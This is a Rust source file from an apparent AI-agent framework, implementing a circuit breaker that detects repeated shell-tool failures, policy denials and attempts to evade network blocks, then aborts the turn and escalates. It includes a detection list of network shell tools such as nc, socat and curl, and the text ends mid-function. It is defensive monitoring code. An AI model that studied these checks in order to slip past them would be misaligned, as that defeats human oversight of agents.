//! Failure-streak circuit breaker [`LoopBreaker`], [`LoopBreakerState`], and `Context` hook.

use crate::local_io::env_or_process;
use impromptu_core::agent::{ToolCall, ToolResult};
use impromptu_core::plugin::EmitMsg;
use impromptu_core::{Context, Event, Func, Output};
use schemars::JsonSchema;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::cmp::Reverse;
use std::collections::BTreeMap;
use std::hash::{DefaultHasher, Hash, Hasher};
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};
use std::path::Path;
use std::sync::Arc;

pub const EVENT_TURN_START: &str = "turn.start";
pub const EVENT_TURN_DONE: &str = "turn.done";
pub const EVENT_STEP_START: &str = "step.start";
pub const EVENT_TOOL_CALL: &str = "tool.call";
pub const EVENT_TOOL_DONE: &str = "tool.done";
pub const LOOP_BREAKER_CONSUMED_EVENTS: &[&str] = &[
    EVENT_TURN_START,
    EVENT_TURN_DONE,
    EVENT_STEP_START,
    EVENT_TOOL_CALL,
    EVENT_TOOL_DONE,
];

pub const EVENT_LOOP_BREAKER_ESCALATE: &str = "loop_breaker.escalate";
pub const TOOL_RUN_SHELL_COMMAND: &str = "run_shell_command";
pub const TOOL_REQUEST_TOOL_ACCESS: &str = "request_tool_access";
pub const SAFE_SHELL_NETWORK_BLOCKED_PREFIX: &str = "[safe_shell:network_blocked]";
pub const NET_BLOCKED_MANDATORY_MARKER: &str = "require_network_namespace=true";
pub const NET_BLOCKED_DENY_MARKER: &str = "explicit deny grant";
pub const NET_BLOCKED_NO_HOST_MARKER: &str = "no literal target host could be verified";

/// Typed event payload emitted on `loop_breaker.escalate`.
#[derive(Debug, Default, Clone, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(default)]
pub struct ShellLoopBreakerEscalatePayload {
    pub target: String,
    pub text: String,
    pub reason: String,
    pub agent: Option<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum NetworkBlockedKind {
    Mandatory,
    Denied,
    NoLiteralHost,
    Escalatable,
}

pub fn classify_network_blocked_line(sample: &str) -> Option<(NetworkBlockedKind, &str)> {
    let line = sample
        .lines()
        .rev()
        .map(str::trim)
        .find(|l| l.starts_with(SAFE_SHELL_NETWORK_BLOCKED_PREFIX))?;
    // Inspect only the fixed summary before `Request approval with ` so arbitrary text inside
    // the scrubbed `command="..."` preview cannot spoof a mandatory/deny/no-host marker.
    let summary = line.split("Request approval with ").next().unwrap_or(line);
    let kind = if summary.contains(NET_BLOCKED_MANDATORY_MARKER) {
        NetworkBlockedKind::Mandatory
    } else if summary.contains(NET_BLOCKED_DENY_MARKER) {
        NetworkBlockedKind::Denied
    } else if summary.contains(NET_BLOCKED_NO_HOST_MARKER) {
        NetworkBlockedKind::NoLiteralHost
    } else {
        NetworkBlockedKind::Escalatable
    };
    Some((kind, line))
}

pub const NON_NETWORK_SCHEMES: &[&str] = &[
    "about", "agent", "aux", "blob", "data", "file", "inproc", "memory", "noop", "proc", "sqlite",
    "stdio", "store", "test", "ui", "unix",
];

pub const STRONG_NET_SIGNATURES: &[&str] = &[
    "network is unreachable",
    "network unreachable",
    "no route to host",
    "could not resolve host",
    "could not resolve hostname",
    "could not resolve proxy",
    "unable to resolve host address",
    "failed to resolve host",
    "failed to resolve address",
    "failed to resolve domain",
    "failed to lookup address information",
    "temporary failure in name resolution",
    "name or service not known",
    "nodename nor servname provided",
    "no address associated with hostname",
    "getaddrinfo failed",
    "getaddrinfo enotfound",
    "getaddrinfo eai_again",
    "nameresolutionerror",
    "dns resolution failed",
    "dns lookup failed",
    "dial tcp: lookup ",
    "curl: (5)",
    "curl: (6)",
    "spurious network error",
    "unable to update registry",
    "npm err! network",
    "npm error network",
];

pub const STRONG_NET_TOKENS: &[&str] = &[
    "enetunreach",
    "ehostunreach",
    "enotfound",
    "eai_again",
    "eai_noname",
    "gaierror",
    "errno 101",
    "os error 101",
    "errno 113",
    "os error 113",
];

pub const CONNECT_NET_SIGNATURES: &[&str] = &[
    "curl: (7)",
    "connection refused",
    "failed to connect to ",
    "unable to access 'http://",
    "unable to access 'https://",
    "unable to access 'git://",
    "unable to access 'ssh://",
    "failed to establish a new connection",
    "newconnectionerror",
    "maxretryerror",
    "urllib.error.urlerror",
    "requests.exceptions.connectionerror",
    "httpx.connecterror",
    "clientconnectorerror",
    "failed to download from https://",
    "failed to download from http://",
    "error connecting to ",
    "ssh: connect to host ",
    "typeerror: fetch failed",
];

pub const CONNECT_NET_TOKENS: &[&str] = &["econnrefused", "errno 111", "os error 111"];


pub fn sample_head_tail(raw: &str, limit: usize) -> String {
    if limit == 0 || raw.is_empty() {
        return String::new();
    }
    let mut head_end = raw.len();
    for (count, (idx, _)) in raw.char_indices().enumerate() {
        if count == limit {
            head_end = idx;
            break;
        }
    }
    if head_end == raw.len() {
        return raw.to_string();
    }
    let mut tail_start = 0usize;
    for (count, (idx, _)) in raw.char_indices().rev().enumerate() {
        tail_start = idx;
        if count + 1 == limit {
            break;
        }
    }
    if tail_start <= head_end {
        return raw.to_string();
    }
    let mut out = String::with_capacity(head_end + 1 + (raw.len() - tail_start));
    out.push_str(&raw[..head_end]);
    out.push('\n');
    out.push_str(&raw[tail_start..]);
    out
}

pub fn is_networked_cli_invocation(cmd: &str, sub: &str) -> bool {
    if matches!(
        cmd,
        "curl"
            | "wget"
            | "nc"
            | "ncat"
            | "netcat"
            | "socat"
            | "ssh"
            | "scp"
            | "sftp"
            | "rsync"
            | "telnet"
            | "ftp"
            | "gh"
    ) {
        return true;
    }
    match cmd {
        "git" => matches!(sub, "push" | "fetch" | "pull" | "clone" | "ls-remote"),
        "cargo" => matches!(
            sub,
            "publish" | "install" | "fetch" | "update" | "add" | "search" | "login"
        ),
        "npm" => matches!(
            sub,
            "publish"
                | "install"
                | "i"
                | "ci"
                | "update"
                | "add"
                | "login"
                | "view"
                | "search"
                | "audit"
        ),
        "pip" | "pip3" => matches!(sub, "install" | "download" | "index" | "search"),
        _ => false,
    }
}

pub fn contains_ident_token(hay: &str, token: &str) -> bool {
    let is_ident = |b: u8| b.is_ascii_alphanumeric() || b == b'_';
    let bytes = hay.as_bytes();
    let mut cursor = 0usize;
    while let Some(rel) = hay[cursor..].find(token) {
        let start = cursor + rel;
        let end = start + token.len();
        let left_ok = start == 0 || !is_ident(bytes[start - 1]);
        let right_ok = end == bytes.len() || !is_ident(bytes[end]);
        if left_ok && right_ok {
            return true;
        }
        cursor = start + 1;
    }
    false
}

pub fn has_network_error_signature(low: &str) -> bool {
    STRONG_NET_SIGNATURES.iter().any(|sig| low.contains(sig))
        || STRONG_NET_TOKENS.iter().any(|tok| contains_ident_token(low, tok))
        || CONNECT_NET_SIGNATURES.iter().any(|sig| low.contains(sig))
        || CONNECT_NET_TOKENS.iter().any(|tok| contains_ident_token(low, tok))
}

pub fn split_shell_segments(cmd: &str) -> (Vec<&str>, bool) {
    let (mut out, mut q, mut start, mut masked, b, mut i) =
        (Vec::new(), 0u8, 0, false, cmd.as_bytes(), 0);
    while i < b.len() {
        let two = q == 0 && b.get(i + 1) == Some(&b[i]) && matches!(b[i], b'|' | b'&');
        if matches!(b[i], b'\'' | b'"') && (q == 0 || q == b[i]) {
            q ^= b[i];
        } else if q == 0 && (matches!(b[i], b';' | b'|' | b'\n') || two) {
            if !two || b[i] == b'|' {
                masked = true;
            }
            out.push(cmd[start..i].trim());
            i += usize::from(two);
            start = i + 1;
        } else if q == 0 && b[i] == b'&' {
            masked = true;
        }
        i += 1;
    }
    out.push(cmd[start..].trim());
    (out, masked)
}

pub fn strip_cmd_wrappers(seg: &str) -> Vec<&str> {
    let (toks, mut i) = (seg.split_whitespace().collect::<Vec<_>>(), 0);
    while let Some(&f) = toks.get(i) {
        let b = f.rsplit('/').next().unwrap_or(f);
        if f.split_once('=').is_some_and(|(k, _)| {
            !k.is_empty() && k.bytes().all(|c| c.is_ascii_alphanumeric() || c == b'_')
        }) {
            i += 1;
        } else if matches!(b, "env" | "command" | "builtin" | "nohup" | "nice" | "time" | "timeout")
        {
            i += 1;
            while i < toks.len() && toks[i].starts_with('-') {
                i += 1 + usize::from(
                    matches!(
                        toks[i],
                        "-u" | "-C" | "-k" | "-s" | "-n" | "--kill-after" | "--signal"
                    ) && i + 1 < toks.len(),
                );
            }
            if b == "timeout" && toks.get(i).is_some_and(|x| x.as_bytes()[0].is_ascii_digit()) {
                i += 1;
            }
        } else {
            break;
        }
    }
    toks[i..].to_vec()
}


fn is_valid_url_scheme(scheme: &str) -> bool {
    let mut bytes = scheme.bytes();
    bytes.next().is_some_and(|b| b.is_ascii_alphabetic())
        && bytes.all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'-' | b'.'))
}

fn validate_ascii_dns_host_pure(raw: &str, is_wildcard: bool) -> Option<String> {
    let host = raw.strip_suffix('.').unwrap_or(raw);
    let max_len = if is_wildcard { 251 } else { 253 };
    if host.is_empty() || host.len() > max_len {
        return None;
    }
    let mut labels = 0usize;
    let mut last = "";
    for label in host.split('.') {
        if label.is_empty() || label.len() > 63 {
            return None;
        }
        let bytes = label.as_bytes();
        if bytes[0] == b'-'
            || bytes[bytes.len() - 1] == b'-'
            || !bytes.iter().all(|b| b.is_ascii_alphanumeric() || *b == b'-')
        {
            return None;
        }
        labels += 1;
        last = label;
    }
    if last.bytes().all(|b| b.is_ascii_digit()) || (is_wildcard && labels < 2) {
        return None;
    }
    Some(host.to_ascii_lowercase())
}

fn parse_url_host_port_pure(host_port: &str) -> Option<String> {
    if host_port.is_empty() || host_port.contains('%') {
        return None;
    }
    let raw_host = if let Some(rest) = host_port.strip_prefix('[') {
        let (inner, after) = rest.split_once(']')?;
        if !after.is_empty() {
            let port = after.strip_prefix(':')?;
            port.parse::<u16>().ok().filter(|&p| p > 0)?;
        }
        return inner.parse::<Ipv6Addr>().ok().map(|ip| ip.to_string());
    } else if host_port.contains(['[', ']']) {
        return None;
    } else if let Some((h, port)) = host_port.split_once(':') {
        port.parse::<u16>().ok().filter(|&p| p > 0)?;
        h
    } else {
        host_port
    };
    if let Ok(ip) = raw_host.parse::<Ipv4Addr>() {
        return Some(ip.to_string());
    }
    validate_ascii_dns_host_pure(raw_host, false)
}

/// Pure ASCII/IP host extraction mirroring `packages/shell`'s `parse_host_target(_, true, false)`
/// without pulling in the `url` crate (non-ASCII IDNA targets fail closed and stay retained).
fn extract_target_host_pure(raw: &str) -> Option<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty()
        || trimmed.starts_with(['-', '.', '/'])
        || trimmed.chars().any(|c| c.is_control() || c.is_whitespace())
        || trimmed.contains(['\\', '$', '`', '{', '}', '*'])
    {
        return None;
    }
    if let Some((scheme, rest)) = trimmed.split_once("://").filter(|(s, _)| is_valid_url_scheme(s)) {
        if NON_NETWORK_SCHEMES.contains(&scheme.to_ascii_lowercase().as_str()) {
            return None;
        }
        let end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
        let raw_auth = &rest[..end];
        if raw_auth.is_empty() || raw_auth.bytes().filter(|&b| b == b'@').count() > 1 {
            return None;
        }
        let host_port = raw_auth.rsplit_once('@').map_or(raw_auth, |(_, h)| h);
        return parse_url_host_port_pure(host_port);
    }
    let before_path = trimmed.split(['/', '?', '#']).next().unwrap_or("");
    // In SCP-style `host:path@name`, `@` after `:` belongs to the remote path, not `user@host`.
    let colon_pos = before_path.find(':').unwrap_or(before_path.len());
    let after_at = match before_path[..colon_pos].rfind('@') {
        Some(at) => &before_path[at + 1..],
        None => before_path,
    };
    if after_at.is_empty() || after_at.contains('%') {
        return None;
    }
    let host_part = if let Some(rest) = after_at.strip_prefix('[') {
        let (ip, after) = rest.split_once(']')?;
        if !after.is_empty() && !after.starts_with(':') {
            return None;
        }
        return ip.parse::<Ipv6Addr>().ok().map(|addr| addr.to_string());
    } else if let Ok(ip) = after_at.parse::<IpAddr>() {
        return Some(ip.to_string());
    } else {
        after_at.split_once(':').map_or(after_at, |(h, _)| h)
    };
    if let Ok(ip) = host_part.parse::<IpAddr>() {
        return Some(ip.to_string());
    }
    let norm = validate_ascii_dns_host_pure(host_part, false)?;
    (norm.contains('.') || norm == "localhost").then_some(norm)
}

fn normalize_net_grant_target_pure(raw: &str) -> Option<String> {
    if raw.chars().any(char::is_control) {
        return None;
    }
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.chars().any(char::is_whitespace) {
        return None;
    }
    if let Some((scheme, rest)) = trimmed.split_once("://") {
        if !scheme.eq_ignore_ascii_case("http") && !scheme.eq_ignore_ascii_case("https") {
            return None;
        }
        let end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
        let raw_auth = &rest[..end];
        if raw_auth.is_empty() || raw_auth.contains(['\\', '@', '*', '?', '%']) {
            return None;
        }
        return parse_url_host_port_pure(raw_auth);
    }
    if trimmed.contains(['@', '/', '\\', '#', '?', '[', ']', '%']) || trimmed == "*" {
        return None;
    }
    if let Some(suffix) = trimmed.strip_prefix("*.") {
        if suffix.contains(['*', ':']) || suffix.parse::<IpAddr>().is_ok() {
            return None;
        }
        return validate_ascii_dns_host_pure(suffix, true).map(|s| format!("*.{s}"));
    }
    if trimmed.contains('*') {
        return None;
    }
    if let Ok(ip) = trimmed.parse::<IpAddr>() {
        return Some(ip.to_string());
    }
    if trimmed.contains(':') {
        return None;
    }
    validate_ascii_dns_host_pure(trimmed, false)
}

fn net_grant_covers_host_pure(pat: &str, host: &str) -> bool {
    let (Some(p), Some(h)) =
        (normalize_net_grant_target_pure(pat), normalize_net_grant_target_pure(host))
    else {
        return false;
    };
    if p == h {
        return true;
    }
    let Some(suffix) = p.strip_prefix("*.") else {
        return false;
    };
    h.parse::<IpAddr>().is_err()
        && h.len() > suffix.len() + 1
        && h.ends_with(suffix)
        && h.as_bytes()[h.len() - suffix.len() - 1] == b'.'
}


const PROBES: &[&str] = &["test", "[", "[[", "grep", "rg", "pgrep", "diff", "cmp"];
const LOOP_BREAKER_SAMPLE_CHARS: usize = 2_048;
const MAX_NET_BLOCKED_DETAIL_CHARS: usize = 512;

pub const LOOP_BREAKER_NAME: &str = "loop_breaker";
pub const STATE_SHELL_LOOP_BREAKER: &str = "shell.loop_breaker";

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(default)]
pub struct PendingCallInfo {
    pub args_hash: u64,
    pub probe: bool,
    pub proxy_or_evasion: bool,
    pub net_cli: bool,
    pub inline_exec: bool,
    pub targets: Vec<String>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(default)]
pub struct LoopBreakerState {
    pub last_sig: Option<String>,
    pub streak: u32,
    pub denial_streak: u32,
    pub turn_denials: u32,
    pub evasion_streak: u32,
    pub net_blocked_streak: u32,
    pub net_blocked_turn_denials: u32,
    pub target_fail_streaks: BTreeMap<String, u32>,
    pub denial_targets: BTreeMap<String, u32>,
    pub tripped: bool,
    pub reason: Option<String>,
    pub pending: BTreeMap<String, PendingCallInfo>,
}

fn ne(s: &str) -> Option<String> {
    (!s.trim().is_empty()).then(|| s.to_owned())
}

/// Replay-safe failure-streak circuit breaker configuration for `impromptu-shell` / `Context`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct LoopBreaker {
    pub max_streak: u32,
    pub shell_tool_name: String,
    pub emit_target: Option<String>,
    pub emit_kind: String,
    pub agent_id: Option<String>,
}

impl Default for LoopBreaker {
    fn default() -> Self {
        Self {
            max_streak: 3,
            shell_tool_name: TOOL_RUN_SHELL_COMMAND.into(),
            emit_target: None,
            emit_kind: EVENT_LOOP_BREAKER_ESCALATE.into(),
            agent_id: None,
        }
    }
}

impl LoopBreaker {
    pub fn max_streak(mut self, n: u32) -> Self {
        self.max_streak = n.max(1);
        self
    }
    pub fn emit_kind(mut self, k: impl AsRef<str>) -> Self {
        if let Some(s) = ne(k.as_ref()) {
            self.emit_kind = s;
        }
        self
    }
    pub fn emit_target(mut self, t: impl AsRef<str>) -> Self {
        self.emit_target = ne(t.as_ref());
        self
    }
    pub fn agent_id(mut self, id: impl AsRef<str>) -> Self {
        self.agent_id = ne(id.as_ref());
        self
    }

    pub fn to_env(&self) -> Vec<(String, String)> {
        let mut out = vec![
            ("IMP_SHELL_MAX_STREAK".into(), self.max_streak.to_string()),
            ("IMP_SHELL_TOOL_NAME".into(), self.shell_tool_name.clone()),
            ("IMP_SHELL_EMIT_KIND".into(), self.emit_kind.clone()),
        ];
        if let Some(t) = &self.emit_target {
            out.push(("IMP_SHELL_EMIT_TARGET".into(), t.clone()));
        }
        if let Some(a) = &self.agent_id {
            out.push(("IMP_SHELL_AGENT_ID".into(), a.clone()));
        }
        out
    }

    pub fn from_env() -> Self {
        Self::from_env_map(&std::collections::BTreeMap::new())
    }

    pub fn from_env_map(env: &std::collections::BTreeMap<String, String>) -> Self {
        let mut cfg = Self::default();
        if let Some(v) = env_or_process(env, "IMP_SHELL_MAX_STREAK") {
            if let Ok(n) = v.trim().parse::<u32>() {
                cfg.max_streak = n.max(1);
            }
        }
        if let Some(v) = env_or_process(env, "IMP_SHELL_TOOL_NAME") {
            if let Some(s) = ne(&v) {
                cfg.shell_tool_name = s;
            }
        }
        if let Some(v) = env_or_process(env, "IMP_SHELL_EMIT_KIND") {
            if let Some(s) = ne(&v) {
                cfg.emit_kind = s;
            }
        }
        if let Some(v) = env_or_process(env, "IMP_SHELL_EMIT_TARGET") {
            cfg.emit_target = ne(&v);
        }
        if let Some(v) = env_or_process(env, "IMP_SHELL_AGENT_ID") {
            cfg.agent_id = ne(&v);
        }
        cfg
    }

    pub fn apply_config_value(&mut self, cfg: &Value) -> Result<(), String> {
        let Some(obj) = cfg.as_object() else {
            return Ok(());
        };
        const KNOWN: &[&str] = &[
            "enabled",
            "max_streak",
            "shell_tool_name",
            "emit_target",
            "emit_kind",
            "agent_id",
        ];
        for key in obj.keys() {
            if !KNOWN.contains(&key.as_str()) {
                return Err(format!("unknown loop_breaker config key '{key}'"));
            }
        }
        if let Some(v) = obj.get("max_streak") {
            let n = v
                .as_u64()
                .ok_or_else(|| "loop_breaker.max_streak must be a positive integer".to_string())?;
            self.max_streak = (n as u32).max(1);
        }
        if let Some(v) = obj.get("shell_tool_name") {
            let s = v
                .as_str()
                .ok_or_else(|| "loop_breaker.shell_tool_name must be a string".to_string())?;
            if let Some(s) = ne(s) {
                self.shell_tool_name = s;
            }
        }
        if let Some(v) = obj.get("emit_target") {
            let s: Option<String> = serde_json::from_value(v.clone())
                .map_err(|e| format!("invalid loop_breaker.emit_target: {e}"))?;
            self.emit_target = s.as_deref().and_then(ne);
        }
        if let Some(v) = obj.get("emit_kind") {
            let s = v
                .as_str()
                .ok_or_else(|| "loop_breaker.emit_kind must be a string".to_string())?;
            if let Some(s) = ne(s) {
                self.emit_kind = s;
            }
        }
        if let Some(v) = obj.get("agent_id") {
            let s: Option<String> = serde_json::from_value(v.clone())
                .map_err(|e| format!("invalid loop_breaker.agent_id: {e}"))?;
            self.agent_id = s.as_deref().and_then(ne);
        }
        Ok(())
    }

    /// Registers an in-process replay-safe `loop_breaker` callback hook onto `ctx`.
    pub fn register(self, ctx: &mut Context) {
        use impromptu_core::annotate_contract_with_lifecycle;
        use impromptu_core::tool::{ContextToolExt, OutputTurnExt};
        let cfg = Arc::new(self);
        let hook = annotate_contract_with_lifecycle(
            Func::on(
                LOOP_BREAKER_NAME,
            LOOP_BREAKER_CONSUMED_EVENTS.iter().copied(),
            move |inp, state| {
                let cfg = Arc::clone(&cfg);
                async move {
                    if inp.event.meta.get("dry_run").and_then(Value::as_bool) == Some(true) {
                        return Ok(Output::default());
                    }
                    let mut st: LoopBreakerState = match impromptu_core::state_get_typed(
                        &state,
                        STATE_SHELL_LOOP_BREAKER,
                    )
                    .await?
                    {
                        Some(s) => s,
                        None => impromptu_core::state_get_typed(&state, LOOP_BREAKER_NAME)
                            .await?
                            .unwrap_or_default(),
                    };
                    let mut out = Output::default();
                    match inp.kind() {
                        EVENT_TURN_START => st.on_turn_start(),
                        EVENT_TURN_DONE => st.on_turn_done(),
                        EVENT_STEP_START => st.on_step_start()?,
                        EVENT_TOOL_CALL => {
                            if let Ok(tc) = inp.parse::<ToolCall>() {
                                let ws_root = inp.ctx().and_then(|c| {
                                    let tr = c.trusted();
                                    ["workspace_cwd", "spawn_cwd"].into_iter().find_map(|k| {
                                        tr.get(k)
                                            .and_then(Value::as_str)
                                            .map(str::trim)
                                            .filter(|s| !s.is_empty())
                                            .map(std::path::PathBuf::from)
                                    })
                                });
                                st.on_tool_call_in(&cfg, &tc, ws_root.as_deref());
                            }
                        }
                        EVENT_TOOL_DONE => {
                            let principal = if cfg.agent_id.is_none() && cfg.emit_target.is_some() {
                                let from_state = impromptu_core::state_get(&state, "agent")
                                    .await
                                    .ok()
                                    .flatten()
                                    .and_then(|v| v.get("principal")?.as_str().and_then(ne));
                                from_state.or_else(|| {
                                    inp.ctx().and_then(|c| {
                                        c.trusted()
                                            .get("principal")
                                            .and_then(Value::as_str)
                                            .and_then(ne)
                                    })
                                })
                            } else {
                                None
                            };
                            if let Some(ev) =
                                st.on_tool_done(&cfg, inp.payload(), principal.as_deref())
                            {
                                out.emit.push(
                                    Event::new(ev.kind, ev.payload).with_priority(ev.priority),
                                );
                            }
                        }
                        _ => {}
                    }
                    out.state_patch
                        .insert(STATE_SHELL_LOOP_BREAKER.into(), Some(json!(&st)));
                    Ok(out.with_plugin_state(LOOP_BREAKER_NAME, &st))
                }
            },
        )
        .with_priority(20),
            "Detect repeated tool failure loops and escalate or abort runaway turns.",
            &[],
            &[EVENT_LOOP_BREAKER_ESCALATE],
            &[STATE_SHELL_LOOP_BREAKER],
            &[STATE_SHELL_LOOP_BREAKER],
            &["shell", "turn"],
        );
        ctx.func(hook);
    }
}

impl impromptu_core::Plugin for LoopBreaker {
    fn name(&self) -> &str {
        LOOP_BREAKER_NAME
    }

    fn register(&self, ctx: &mut Context) -> Result<(), String> {
        self.clone().register(ctx);
        Ok(())
    }
}

#[derive(Deserialize)]
struct ToolDoneInfo {
    ok: bool,
    result: ToolResult,
}

impl LoopBreakerState {
    pub fn on_turn_start(&mut self) {
        *self = Self::default();
    }

    pub fn on_turn_done(&mut self) {
        if self.tripped {
            *self = Self::default();
        }
    }

    pub fn on_step_start(&self) -> Result<(), String> {
        if self.tripped {
            return Err(self.reason.clone().unwrap_or_else(|| "repeated failure".into()));
        }
        Ok(())
    }

    pub fn on_tool_call(&mut self, cfg: &LoopBreaker, tc: &ToolCall) {
        self.on_tool_call_in(cfg, tc, None);
    }

    /// Records a pending tool call, normalizing/dropping extracted targets against an explicit
    /// `workspace_root` (kept replay-safe: never reads ambient process cwd).
    pub fn on_tool_call_in(
        &mut self,
        cfg: &LoopBreaker,
        tc: &ToolCall,
        workspace_root: Option<&Path>,
    ) {
        if tc.id.is_empty() {
            return;
        }
        let args_hash = hash_tool_args(cfg, tc);
        let cmd = tc.args["command"].as_str().unwrap_or("");
        let segs = split_shell_segments(cmd).0;
        let tok = segs.last().and_then(|s| strip_cmd_wrappers(s).first().copied());
        let probe = tc.name == cfg.shell_tool_name && tok.is_some_and(|t| PROBES.contains(&t));
        let (pkg_proxy, net_cli, inline_exec) = classify_evasion_call(cfg, tc, &segs);
        let targets = extract_call_targets(cfg, tc, cmd, workspace_root);
        self.pending.insert(
            tc.id.clone(),
            PendingCallInfo {
                args_hash,
                probe,
                proxy_or_evasion: pkg_proxy,
                net_cli,
                inline_exec,
                targets,
            },
        );
    }

    pub fn on_tool_done(
        &mut self,
        cfg: &LoopBreaker,
        payload: &Value,
        principal: Option<&str>,
    ) -> Option<EmitMsg> {
        let Ok(td) = serde_json::from_value::<ToolDoneInfo>(payload.clone()) else {
            return None;
        };
        let (res, pending) =
            (&td.result, self.pending.remove(&td.result.id).unwrap_or_default());
        let (ok_s, err_s) = (res.output.as_deref().ok(), res.output.as_ref().err().map(String::as_str));
        let raw_sample = sample_head_tail(err_s.or(ok_s).unwrap_or(""), LOOP_BREAKER_SAMPLE_CHARS);
        let net_blocked = (res.name == cfg.shell_tool_name)
            .then(|| classify_network_blocked_line(&raw_sample))
            .flatten();
        let code =
            ok_s.and_then(|o| o.strip_prefix("exit_code:")?.lines().next()?.trim().parse::<i32>().ok());
        let sh_fail = res.name == cfg.shell_tool_name
            && code.is_some_and(|c| c != 0 && (!(pending.probe && c == 1) || net_blocked.is_some()));
        if td.ok && err_s.is_none() && !sh_fail {
            let aod_outcome = (res.name == TOOL_REQUEST_TOOL_ACCESS)
                .then(|| ok_s.and_then(parse_aod_tool_outcome))
                .flatten();
            self.last_sig = None;
            self.streak = 0;
            self.denial_streak = 0;
            self.evasion_streak = 0;
            match aod_outcome {
                Some(AodToolOutcome::Pending) => {
                    // Keep `net_blocked_streak` and `turn_denials` intact so retrying a blocked
                    // host while approval is still pending cannot bypass the breaker.
                }
                Some(AodToolOutcome::Granted { net_target }) => {
                    self.net_blocked_streak = 0;
                    if let Some(pat) = net_target.as_deref() {
                        self.turn_denials =
                            self.turn_denials.saturating_sub(self.net_blocked_turn_denials);
                        self.net_blocked_turn_denials = 0;
                        self.denial_targets.retain(|k, _| {
                            !extract_target_host_pure(k)
                                .is_some_and(|h| net_grant_covers_host_pure(pat, &h))
                        });
                    }
                }
                None => {
                    self.net_blocked_streak = 0;
                }
            }
            if pending.probe {
                for target in &pending.targets {
                    self.target_fail_streaks.remove(target);
                }
            } else {
                // Any non-probe tool success (e.g. editing a source file between failing test runs)
                // resets consecutive target failure streaks so iterative edit-compile-test loops do
                // not false-trip; persistent denial targets remain tracked in `denial_targets`.
                self.target_fail_streaks.clear();
            }
            self.tripped = false;
            self.reason = None;
            return None;
        }
        let err: String = err_s.or(ok_s).unwrap_or("tool call failed").chars().take(120).collect();
        let sig = format!("{}:{:016x}:{err}", res.name, pending.args_hash);
        self.streak = if self.last_sig.as_deref() == Some(&sig) { self.streak + 1 } else { 1 };
        self.last_sig = Some(sig);

        let max_streak = cfg.max_streak.max(1);
        let is_denial = net_blocked.is_some() || is_policy_denial(err_s, td.ok, &raw_sample, &err);
        if is_denial {
            self.denial_streak += 1;
            self.turn_denials += 1;
        } else {
            self.denial_streak = 0;
        }
        if let Some((kind, _)) = net_blocked {
            self.net_blocked_streak += 1;
            if kind == NetworkBlockedKind::Escalatable {
                self.net_blocked_turn_denials += 1;
            }
        } else {
            self.net_blocked_streak = 0;
        }

        let evasion_hit = net_blocked.is_some()
            || pending.proxy_or_evasion
            || (pending.net_cli
                && (self.turn_denials > 0
                    || self.evasion_streak > 0
                    || is_denial
                    || is_network_unreachable_sample(&raw_sample)))
            || (pending.inline_exec && (self.turn_denials > 0 || is_denial));
        if evasion_hit {
            self.evasion_streak += 1;
        } else {
            self.evasion_streak = 0;
        }

        let mut tripped_target: Option<(String, u32)> = None;
        for target in &pending.targets {
            let count = self.target_fail_streaks.entry(target.clone()).or_insert(0);
            *count += 1;
            if *count >= max_streak && tripped_target.is_none() {
                tripped_target = Some((target.clone(), *count));
            }
            if is_denial {
                let dcount = self.denial_targets.entry(target.clone()).or_insert(0);
                *dcount += 1;
                if *dcount >= max_streak && tripped_target.is_none() {
                    tripped_target = Some((target.clone(), *dcount));
                }
            }
        }

        let max_turn_denials = max_streak.saturating_add(1);
        let any_trip = self.net_blocked_streak >= max_streak
            || self.streak >= max_streak
            || self.denial_streak >= max_streak
            || self.turn_denials >= max_turn_denials
            || self.evasion_streak >= max_streak
            || tripped_target.is_some();
        let trip_reason = if let (true, Some((kind, line))) = (any_trip, net_blocked) {
            let count = self
                .net_blocked_streak
                .max(self.streak)
                .max(if self.turn_denials >= max_turn_denials {
                    self.turn_denials
                } else {
                    self.denial_streak.max(self.evasion_streak)
                })
                .max(tripped_target.as_ref().map_or(0, |(_, c)| *c));
            Some(format_net_blocked_trip_reason(&res.name, kind, count, line))
        } else if self.streak >= max_streak {
            Some(format!("{} failed {} consecutive times: {err}", res.name, self.streak))
        } else if self.denial_streak >= max_streak {
            Some(format!(
                "cross-tool policy/permission denial loop ({} consecutive denials, last={}): {err}",
                self.denial_streak, res.name
            ))
        } else if self.turn_denials >= max_turn_denials {
            Some(format!(
                "repeated policy/permission evasion loop ({} denials in turn, last={}): {err}",
                self.turn_denials, res.name
            ))
        } else if self.evasion_streak >= max_streak {
            Some(format!(
                "package-proxy/evasion failure loop ({} consecutive failures, last={}): {err}",
                self.evasion_streak, res.name
            ))
        } else if let Some((target, count)) = tripped_target {
            Some(format!(
                "cross-tool repeated failure targeting '{target}' ({count} failures, last={}): {err}",
                res.name
            ))
        } else {
            None
        };

        let r = trip_reason?;
        let emit = cfg.emit_target.as_deref().map(|target| {
            let p = principal.and_then(ne);
            let agent = cfg.agent_id.clone().or(p);
            let who = agent.as_deref().unwrap_or("step");
            let text = format!("[escalation] loop-breaker aborted {who}: {r}");
            let payload = serde_json::to_value(ShellLoopBreakerEscalatePayload {
                target: target.to_string(),
                text,
                reason: r.clone(),
                agent,
            })
            .unwrap_or(Value::Null);
            EmitMsg {
                kind: cfg.emit_kind.clone(),
                payload,
                parts: Vec::new(),
                priority: 10,
                ..Default::default()
            }
        });
        (self.tripped, self.reason) = (true, Some(r));
        emit
    }
}

enum AodToolOutcome {
    Granted { net_target: Option<String> },
    Pending,
}

fn parse_aod_tool_outcome(raw: &str) -> Option<AodToolOutcome> {
    let val: Value = serde_json::from_str(raw.trim()).ok()?;
    match val.get("status").and_then(Value::as_str)? {
        "granted" => {
            let net_target = val
                .get("scope")
                .and_then(Value::as_str)
                .and_then(|s| s.trim().strip_prefix("net:"))
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(str::to_string);
            Some(AodToolOutcome::Granted { net_target })
        }
